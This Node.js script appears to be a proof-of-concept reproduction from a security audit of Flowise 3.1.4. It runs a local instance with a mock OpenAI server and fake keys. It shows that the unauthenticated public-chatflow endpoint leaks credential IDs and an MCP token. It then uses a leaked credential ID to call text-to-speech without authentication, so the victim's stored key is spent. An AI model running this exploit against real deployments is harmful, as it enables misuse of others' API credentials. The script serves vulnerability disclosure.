import { spawn } from "node:child_process";
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync } from "node:fs";
import { createServer } from "node:http";
import { tmpdir } from "node:os";
import { join } from "node:path";

const reproDir = process.env.FLOWISE_LIVE_DIR;
if (!reproDir || !existsSync(join(reproDir, "node_modules/flowise/bin/run"))) {
  console.error("Set FLOWISE_LIVE_DIR to an install containing flowise@3.1.4");
  process.exit(1);
}
const flowisePackage = JSON.parse(
  readFileSync(join(reproDir, "node_modules/flowise/package.json"), "utf8"),
);
if (flowisePackage.version !== "3.1.4") {
  console.error(`Expected flowise@3.1.4, found ${flowisePackage.version}`);
  process.exit(1);
}

const victimKey = "sk-audit-victim-key-12345";
const mockRequests = [];
const mockServer = createServer((req, res) => {
  let body = "";
  req.on("data", (chunk) => {
    body += chunk;
  });
  req.on("end", () => {
    mockRequests.push({ method: req.method, url: req.url, headers: req.headers, body });
    if (req.method === "POST" && req.url.startsWith("/v1/audio/speech")) {
      res.writeHead(200, { "Content-Type": "audio/mpeg" });
      res.end(Buffer.from("ID3MOCKAUDIO-" + "A".repeat(128)));
      return;
    }
    res.writeHead(404, { "Content-Type": "application/json" });
    res.end(JSON.stringify({ error: "mock only supports /v1/audio/speech" }));
  });
});
await new Promise((resolve) => mockServer.listen(0, "127.0.0.1", resolve));
const mockPort = mockServer.address().port;

const homeDir = mkdtempSync(join(tmpdir(), "flowise-live-home-"));
const dataDir = join(homeDir, "data");
mkdirSync(dataDir, { recursive: true });
const port = 33550;
const base = `http://127.0.0.1:${port}`;
const server = spawn(process.execPath, [join(reproDir, "node_modules/flowise/bin/run"), "start"], {
  cwd: reproDir,
  env: {
    ...process.env,
    HOME: homeDir,
    DATABASE_TYPE: "sqlite",
    DATABASE_PATH: dataDir,
    PORT: String(port),
    OPENAI_BASE_URL: `http://127.0.0.1:${mockPort}/v1`,
  },
  stdio: ["ignore", "pipe", "pipe"],
  detached: true,
});
let serverOutput = "";
server.stdout.on("data", (chunk) => {
  serverOutput += chunk;
});
server.stderr.on("data", (chunk) => {
  serverOutput += chunk;
});

const stopServer = () => {
  try {
    process.kill(-server.pid, "SIGTERM");
  } catch {}
};
process.on("exit", () => {
  stopServer();
  mockServer.close();
  rmSync(homeDir, { recursive: true, force: true });
});

try {
  const deadline = Date.now() + 90000;
  let ready = false;
  while (Date.now() < deadline && !ready) {
    try {
      const response = await fetch(`${base}/api/v1/ping`, { signal: AbortSignal.timeout(2000) });
      ready = response.ok;
    } catch {
      await new Promise((resolve) => setTimeout(resolve, 500));
    }
  }
  if (!ready) throw new Error(`Flowise did not start: ${serverOutput.slice(-4000)}`);

  const email = `owner-${process.pid}@example.com`;
  const register = await fetch(`${base}/api/v1/account/register`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({
      user: { name: "Audit Owner", email, credential: "StrongPassw0rd!123" },
    }),
  });
  if (register.status !== 201)
    throw new Error(`register failed ${register.status}: ${await register.text()}`);

  const login = await fetch(`${base}/api/v1/auth/login`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ email, password: "StrongPassw0rd!123" }),
  });
  if (!login.ok) throw new Error(`login failed ${login.status}: ${await login.text()}`);
  const cookie = login.headers
    .getSetCookie()
    .map((entry) => entry.split(";")[0])
    .join("; ");

  const credentialResponse = await fetch(`${base}/api/v1/credentials`, {
    method: "POST",
    headers: { "Content-Type": "application/json", Cookie: cookie, "x-request-from": "internal" },
    body: JSON.stringify({
      name: "Victim OpenAI TTS Key",
      credentialName: "openAIApi",
      plainDataObj: { openAIApiKey: victimKey },
    }),
  });
  if (!credentialResponse.ok) {
    throw new Error(
      `credential failed ${credentialResponse.status}: ${await credentialResponse.text()}`,
    );
  }
  const credential = await credentialResponse.json();
  const credentialId = credential.id;

  const chatflowResponse = await fetch(`${base}/api/v1/chatflows`, {
    method: "POST",
    headers: { "Content-Type": "application/json", Cookie: cookie, "x-request-from": "internal" },
    body: JSON.stringify({
      name: "Audit Public Chatbot",
      type: "CHATFLOW",
      flowData: JSON.stringify({
        nodes: [
          {
            id: "n1",
            position: { x: 0, y: 0 },
            data: {
              id: "n1",
              name: "chatOpenAI",
              label: "ChatOpenAI",
              credential: credentialId,
              inputs: { modelName: "gpt-4o-mini", openAIApiKey: "sk-inline-secret-in-node" },
              inputParams: [{ name: "openAIApiKey", type: "password" }],
            },
          },
        ],
        edges: [],
      }),
      isPublic: true,
      chatbotConfig: JSON.stringify({
        fullFileUpload: { status: true, allowedMimeTypes: ["image/png"] },
      }),
      speechToText: JSON.stringify({ openai: { status: true, credentialId } }),
      textToSpeech: JSON.stringify({
        openai: { status: true, credentialId, voice: "alloy", model: "gpt-4o-mini-tts" },
      }),
      mcpServerConfig: JSON.stringify({ token: "0123456789abcdef0123456789abcdef", servers: [] }),
    }),
  });
  if (!chatflowResponse.ok) {
    throw new Error(`chatflow failed ${chatflowResponse.status}: ${await chatflowResponse.text()}`);
  }
  const chatflow = await chatflowResponse.json();

  const publicResponse = await fetch(`${base}/api/v1/public-chatflows/${chatflow.id}`);
  const publicBody = await publicResponse.text();
  const publicJson = JSON.parse(publicBody);

  const ttsResponse = await fetch(`${base}/api/v1/text-to-speech/generate`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({
      provider: "openai",
      credentialId,
      voice: "alloy",
      text: "hello from unauthenticated attacker",
      chatId: "attacker-chat",
      chatMessageId: "attacker-msg",
    }),
  });
  const ttsBody = await ttsResponse.text();

  const providerRequest = mockRequests.find(
    (entry) => entry.method === "POST" && entry.url.startsWith("/v1/audio/speech"),
  );
  console.log(`flowiseVersion=${flowisePackage.version}`);
  console.log(`nodeVersion=${process.version}`);
  console.log(`credentialId=${credentialId}`);
  console.log(`chatflowId=${chatflow.id}`);
  console.log(`publicChatflowStatus=${publicResponse.status}`);
  console.log(`publicChatflowAuthHeaderSent=none`);
  console.log(`leakedTextToSpeechHasCredential=${publicJson.textToSpeech.includes(credentialId)}`);
  console.log(`leakedSpeechToTextHasCredential=${publicJson.speechToText.includes(credentialId)}`);
  console.log(`leakedMcpToken=${JSON.parse(publicJson.mcpServerConfig).token}`);
  console.log(
    `flowDataNodeCredentialStripped=${!JSON.parse(publicJson.flowData).nodes[0].data.credential}`,
  );
  console.log(`ttsStatus=${ttsResponse.status}`);
  console.log(`ttsContentType=${ttsResponse.headers.get("content-type")}`);
  console.log(`ttsAuthHeaderSent=none`);
  console.log(`ttsHasStart=${ttsBody.includes("event: tts_start")}`);
  console.log(`ttsHasData=${ttsBody.includes("event: tts_data")}`);
  console.log(`ttsHasEnd=${ttsBody.includes("event: tts_end")}`);
  console.log(`mockProviderMethod=${providerRequest?.method}`);
  console.log(`mockProviderUrl=${providerRequest?.url}`);
  console.log(`mockProviderAuthorization=${providerRequest?.headers.authorization}`);
  console.log(`mockProviderBody=${providerRequest?.body}`);
} finally {
  stopServer();
  await new Promise((resolve) => mockServer.close(resolve));
  rmSync(homeDir, { recursive: true, force: true });
}
